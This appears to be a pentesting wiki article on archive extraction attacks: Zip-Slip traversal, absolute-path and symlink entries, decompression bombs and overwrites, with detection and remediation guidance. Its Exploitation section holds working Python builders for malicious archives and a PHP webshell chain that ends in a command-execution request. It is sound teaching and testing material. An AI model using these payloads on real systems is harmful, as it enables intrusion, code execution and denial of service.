# Archive Extraction Attacks

When an application accepts an uploaded archive and extracts it, the entry names and metadata inside the archive are attacker-controlled input to the filesystem, so a crafted archive can write files outside the destination directory, plant symlinks, or exhaust resources on decompression.

---

## Overview

Extracting an archive feels like reading data, but it is really a sequence of *writes* whose destinations come from inside the archive. Each entry carries a name, and a naive extractor computes the output path by joining the destination directory with that name. If the name contains `../`, the join escapes the directory. If the name is absolute, the join may ignore the destination entirely. If the entry is a symlink, later entries can be redirected through it. And the *sizes* inside the archive are attacker-chosen too, so a tiny upload can decompress to something that fills the disk.

This is the same root failure as the rest of the module — trusting an attacker-supplied name as a path — but one layer down. The upload filter may have correctly validated that the file is a legitimate ZIP or tar, and that validation is beside the point: the danger is not the archive's format but the *paths it names for extraction*. A perfectly valid ZIP is exactly what a Zip-Slip attack ships.

Four distinct attacks live here, and they are worth separating because they have different preconditions and different fixes:

| Attack | Mechanism | Primary outcome |
| --- | --- | --- |
| Zip-Slip (path traversal) | Entry name contains `../` or is absolute | Arbitrary file write outside the destination |
| Symlink entry | Archive contains a symlink; later entries write through it, or it is followed on read | Write or read outside the destination; file disclosure |
| Decompression bomb | High compression ratio, or nested/recursive archives | Disk and memory exhaustion, denial of service |
| Path collision / overwrite | Entries deliberately overwrite existing files, or each other | Clobber application code, config, or a prior safe entry |

The reason this note stands apart from [[Upload-Filter-Bypass]] is that none of these is defeated by validating the *upload*. They are defeated only at the *extraction* step, by refusing to write any entry whose resolved path leaves the destination and by capping what decompression is allowed to produce.

> [!warning] Authorized testing only
> A Zip-Slip payload writes attacker-chosen files to arbitrary locations on the target, and a decompression bomb can take a production host down. Both are high-impact and both persist or disrupt beyond your session. Test only against systems you own or are explicitly authorized in writing to test, keep bombs small enough to prove the ratio without actually exhausting a shared host, and clean up every file you write.

---

## How It Works

### Zip-Slip: the entry name is a path traversal

ZIP entry names may contain slashes, and nothing in the format forbids `../`. A vulnerable extractor does the obvious, dangerous thing:

```python
# VULNERABLE — joins destination with an attacker-controlled name.
import zipfile, os
def extract(archive, dest):
    with zipfile.ZipFile(archive) as z:
        for member in z.infolist():
            target = os.path.join(dest, member.filename)   # ../../ escapes here
            os.makedirs(os.path.dirname(target), exist_ok=True)
            if not member.is_dir():
                with open(target, 'wb') as f:
                    f.write(z.read(member))
```

Building the malicious archive is trivial, because the ZIP libraries let you write any name you like — the format permits it, only careful *extractors* refuse it:

```python
import zipfile
with zipfile.ZipFile('slip.zip', 'w') as z:
    z.writestr('good.txt', 'hello')
    z.writestr('../../evil.txt', 'pwned')   # traversal in the entry name
```

Verified on this host: the vulnerable extractor above, given `slip.zip` with a destination of `.../d4`, resolves the second entry to `/tmp/evil.txt` — two directories above the destination — and writes it there. `os.path.join(dest, '../../evil.txt')` collapses to a path outside `dest`, exactly as intended by the attacker.

The impact tier depends on *where* traversal can reach. A writable path to application source is code execution on next request; to a cron directory or `authorized_keys` is persistence; to a web-root `.htaccess` chains into [[Server-Config-File-Upload]]. The write primitive is generic; the target list is the engagement.

Crucially, the standard tools resist this and homemade loops do not — a key testing insight:

```text
unzip slip.zip     -> "skipped ../ path component(s)"  then extracts to d2/evil.txt (contained)
7z x slip.zip      -> extracts safely within the destination
custom os.path.join loop -> writes /tmp/evil.txt  (ESCAPED)
```

Verified here: `unzip` explicitly strips leading `../` components and reports doing so, and `7z` stays inside the destination. The vulnerability almost always lives in *application code that re-implements extraction*, not in the mature command-line tools. That is where to look.

### Absolute-path entries

A relative traversal has to climb out with `../`. An absolute entry name like `/etc/cron.d/evil` or `/var/www/html/shell.php` names the destination directly. `os.path.join(dest, '/etc/cron.d/evil')` in Python discards `dest` entirely and returns `/etc/cron.d/evil`, because joining with an absolute component resets the path. Windows adds drive-letter and UNC variants (`C:\...`, `\\host\share\...`). Any extractor that does not explicitly reject absolute names is vulnerable to the simpler-than-traversal case.

### Symlink entries

Both tar and ZIP can store symbolic links as entries. Two attacks follow:

- **Write-through**: entry 1 is a symlink `link -> /var/www/html`; entry 2 is `link/shell.php`. If the extractor creates the symlink and then writes the second entry by following it, the payload lands in the web root regardless of the destination. This defeats a naive "reject `../`" check because entry 2's name contains no traversal at all — the escape is in the symlink it passes through.
- **Read-through / disclosure**: an archive stores a symlink to `/etc/passwd`; an application that extracts and then *serves* or *re-archives* the tree follows the link and discloses the target. This is the archive analogue of following symlinks on any file operation.

tar is the more common carrier because symlinks are first-class tar entry types; ZIP stores them via a Unix mode flag in the external attributes, which many extractors ignore (treating them as regular files) — so the symlink attack is stack-dependent and must be tested against the specific extractor.

### Decompression bombs

Compression ratio is attacker-controlled, so the ratio of *output produced* to *bytes uploaded* is unbounded from the server's perspective. Verified here, a 51 KB ZIP expands to 50 MB — a ratio of roughly 1029:1 — from a single highly-compressible entry:

```python
import zipfile
with zipfile.ZipFile('bomb.zip', 'w', zipfile.ZIP_DEFLATED, compresslevel=9) as z:
    z.writestr('big.txt', '\0' * (50 * 1024 * 1024))
# compress_size 50970  file_size 52428800  ratio ~1029
```

DEFLATE caps a single pass at roughly 1032:1, so the headline bombs go further with **nesting** — an archive containing archives containing archives — where the multiplicative ratio reaches the billions-to-one of the infamous `42.zip`. An extractor that recurses into nested archives, or simply an application that extracts a single layer with no size cap, exhausts disk or memory. Note that `zip -r`-style listing shows the declared uncompressed size in the central directory, so a well-behaved extractor can *check the ratio before writing a single byte* — the information needed to refuse the bomb is in the archive metadata.

The library version underneath the extractor matters for a related reason: the DEFLATE implementation itself has had memory-corruption bugs. **CVE-2018-25032** (published 2022-03-25, CVSS 3.1 base 7.5, `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`, per NVD) is a memory-corruption flaw in zlib before 1.2.12 triggered when *compressing* input with many distant matches — relevant to any service that recompresses attacker-influenced data. Verify the linked zlib version against this before citing it for a given target.

### Path collision and overwrite

Entries can name paths that already exist, or that a prior safe entry created. An archive whose first entry is a legitimate config and whose second entry overwrites it, or that overwrites an application file the server will next execute, uses extraction as an arbitrary-overwrite primitive even without traversal. Extractors that write entries in order with `exist_ok=True` and no overwrite policy honour this silently.

---

## Finding It

1. **Confirm the application extracts, not just stores.** Upload a benign multi-file archive and observe whether the individual files appear, are listed, or are served — extraction is the precondition for every attack here.
2. **Probe traversal first.** Upload an archive with one benign entry and one `../` entry pointing somewhere observable but harmless (a readable status file, a scratch path). If the traversal entry lands outside the destination, you have arbitrary write. Escalate the target carefully and only with authorization.
3. **Test absolute names** as the simpler variant if relative traversal is filtered — the two are filtered separately in buggy code.
4. **Test symlink handling** by including a symlink entry to a known-readable file and checking whether a subsequent read/serve follows it; then test write-through with a symlink-then-write pair.
5. **Measure the ratio gate with a small bomb.** A modest 10:1 or 100:1 archive tells you whether *any* ratio cap exists without endangering the host. Only escalate ratio with explicit sign-off, and never to actual exhaustion on shared infrastructure.
6. **Identify the extractor.** A mature CLI (`unzip`, `7z`, GNU `tar`) behind the feature is far safer than an in-house loop. If you can determine the language and library — from errors, timing, or [[Git-History-Secret-Mining|source access]] — you know which class of bug to expect. `unzip` reporting "skipped ../ path component(s)" is a strong signal the app shells out to `unzip` and is likely contained.

Building test archives with traversal or absolute entries requires a library that lets you set arbitrary names — Python's `zipfile`/`tarfile` `writestr`/`addfile` do, as shown above — because the command-line packers normalise names and will not produce the malicious entry for you.

---

## Exploitation

A Zip-Slip chain to code execution against a PHP application that extracts uploaded archives into a web-served directory:

```python
# Build an archive whose entry escapes into the web root and lands as PHP.
import zipfile
with zipfile.ZipFile('avatar-pack.zip', 'w') as z:
    z.writestr('profile.jpg', open('real.jpg', 'rb').read())          # looks legitimate
    z.writestr('../../../../var/www/html/uploads/shell.php',
               '<?php system($_GET["c"]); ?>')                        # the payload
```

Upload `avatar-pack.zip` to the endpoint that extracts avatar packs. The first entry satisfies any "the archive contains an image" sanity check; the second escapes the extraction directory and writes a webshell into a served path. Then:

```http
GET /uploads/shell.php?c=id HTTP/1.1
Host: target.example
```

The number of `../` needed is the depth from the extraction directory to the target; enumerate it by observing where a probe entry lands, or overshoot — leading `../` past the filesystem root are typically clamped to root, so an over-deep path still resolves.

Where the extraction directory forbids execution, aim the traversal at a `.htaccess` in that directory instead and chain into [[Server-Config-File-Upload]], or at an application source file that the framework will `include` next request.

The symlink write-through variant, against a tar-extracting endpoint:

```python
import tarfile, io, os
with tarfile.open('link-pack.tar', 'w') as t:
    # entry 1: a symlink pointing at the web root
    li = tarfile.TarInfo('pub'); li.type = tarfile.SYMTYPE; li.linkname = '/var/www/html'
    t.addfile(li)
    # entry 2: writes THROUGH the symlink — its own name contains no traversal
    data = b'<?php system($_GET["c"]); ?>'
    fi = tarfile.TarInfo('pub/shell.php'); fi.size = len(data)
    t.addfile(fi, io.BytesIO(data))
```

An extractor that creates the symlink and then follows it while writing `pub/shell.php` lands the shell in the web root, defeating any check that only looks for `../` in entry names.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Arbitrary file write | The core Zip-Slip / absolute-path / symlink outcome; destination is attacker-chosen within filesystem permissions |
| Remote code execution | A write to a served script path, an included source file, or a cron/startup location |
| Configuration hijack | A write to `.htaccess`/`web.config` in a served directory chains into [[Server-Config-File-Upload]] |
| Persistence | Writes to cron, `authorized_keys`, systemd units, or startup scripts survive reboot and cleanup |
| Denial of service | Decompression bombs exhaust disk or memory; nested bombs multiply the ratio without bound |
| File disclosure | Symlink entries followed on read or re-archive leak arbitrary readable files |
| Overwrite of live files | Path collisions clobber application code, configuration, or prior entries |

---

## Detection

- **Reject-and-log at extraction.** An extractor that refuses an entry for leaving the destination should log the entry name — a `../`, absolute, or symlink entry in an uploaded archive is unambiguous malicious intent and a high-value alert.
- **Filesystem monitoring outside the destination.** Any file appearing outside the intended extraction directory as a result of an upload is a compromise indicator; watching the *parent* directories with `auditd`/`inotify` catches escapes the extractor missed.
- **Ratio and size anomalies.** Log the uploaded size and the produced size per extraction and alert on a high ratio or an absolute output size beyond policy — the bomb reveals itself as an extraction that produces far more than it received.
- **Extraction that fills disk.** Sudden disk-usage spikes correlated with an upload are the bomb's operational signature; a per-extraction disk quota converts the DoS into a clean rejection.
- **Symlink creation in extraction trees.** A symlink appearing in a user-content directory is almost never legitimate and is worth alerting on directly.
- **Nested-archive depth.** An extractor that recurses should count depth and alert on archives-within-archives beyond a shallow limit.

---

## Remediation

1. **Resolve every entry path and confirm containment before writing.** Compute the absolute target, resolve it, and verify it is still inside the destination directory. Reject anything that is not. This single check defeats Zip-Slip, absolute paths, and symlink write-through in one place:

   ```python
   import os, zipfile
   def safe_extract(archive, dest):
       dest = os.path.realpath(dest)
       with zipfile.ZipFile(archive) as z:
           for m in z.infolist():
               target = os.path.realpath(os.path.join(dest, m.filename))
               if not (target == dest or target.startswith(dest + os.sep)):
                   raise ValueError(f'blocked entry escaping destination: {m.filename!r}')
               if m.is_dir():
                   os.makedirs(target, exist_ok=True)
               else:
                   os.makedirs(os.path.dirname(target), exist_ok=True)
                   with open(target, 'wb') as f:      # 'wb' — no follow, no append
                       f.write(z.read(m))
   ```

   The `realpath` on the *target* (not the entry name) is what closes the symlink write-through hole, because it resolves any symlink already created and re-checks containment.

2. **Use `tarfile`'s extraction filter (Python 3.12+).** The standard library added filters precisely for this. Verified on this host (Python 3.13.14), `extractall(..., filter='data')` rejects a traversal entry with `OutsideDestinationError: '../../evil' would be extracted to '/tmp/evil', which is outside the destination`. Python 3.14 makes `'data'` the default; on 3.12–3.13 pass it explicitly, because the pre-filter default extracts unsafely and only warns.

   ```python
   import tarfile
   with tarfile.open(uploaded) as t:
       t.extractall(dest, filter='data')   # rejects traversal, absolute paths, unsafe links
   ```

3. **Reject absolute and drive-qualified names explicitly**, and reject symlink/hardlink entry types unless you have a specific reason to allow them (you rarely do for user uploads).
4. **Cap the extraction.** Enforce a maximum output size, a maximum per-entry size, a maximum file count, and a maximum compression ratio — checkable from the central-directory metadata *before* writing. Impose a disk quota on the extraction directory as a backstop.
5. **Refuse nested archives** for untrusted input, or bound recursion depth to one, so a bomb cannot multiply.
6. **Extract with least privilege into an isolated location** — a dedicated unprivileged user, a scratch directory outside the web root, ideally a container or a `chroot` — so even a successful escape lands somewhere inert.
7. **Prefer a mature extractor over a hand-rolled loop.** `unzip`, `7z`, and GNU `tar` already strip traversal components; most Zip-Slip findings are in application code that re-implemented extraction. If you must extract in code, use the containment check above rather than a bare `os.path.join`.
8. **Keep the compression library patched** (zlib ≥ 1.2.12 for CVE-2018-25032, verified against NVD) since the DEFLATE codec itself is attack surface when recompressing attacker-influenced data.

---

## References

- [Snyk — Zip Slip vulnerability research](https://security.snyk.io/research/zip-slip-vulnerability)
- [Python docs — tarfile extraction filters](https://docs.python.org/3/library/tarfile.html#extraction-filters)
- [Python docs — zipfile](https://docs.python.org/3/library/zipfile.html)
- [OWASP Cheat Sheet Series — File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
- [NVD — CVE-2018-25032 (zlib DEFLATE memory corruption)](https://nvd.nist.gov/vuln/detail/CVE-2018-25032)
- [CWE-22 — Improper Limitation of a Pathname to a Restricted Directory](https://cwe.mitre.org/data/definitions/22.html)
- [CWE-409 — Improper Handling of Highly Compressed Data (Data Amplification)](https://cwe.mitre.org/data/definitions/409.html)

---

## Related

- [[Upload-Filter-Bypass]] — the same trust-the-supplied-name failure at the upload layer; archive extraction is the layer beneath it.
- [[Server-Config-File-Upload]] — a Zip-Slip write aimed at `.htaccess`/`web.config` chains directly into this.
- [[Polyglot-Files]] — an image/ZIP polyglot passes an image filter and then reaches an extractor as a live archive.
- [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]] — where an extracted-but-non-executing payload is executed via an inclusion sink.
- [[Python-Sink-Taxonomy]] — `zipfile`/`tarfile` extraction and `os.path.join` as sinks when reviewing this white-box.
- [[Misconfiguration-Vulnerabilities]] — the filesystem permissions and isolation that decide how far an escape reaches.
- [[File-Upload-Vulnerabilities]] — the module hub; this is the archive-extraction-escape row of its attack-surface table.
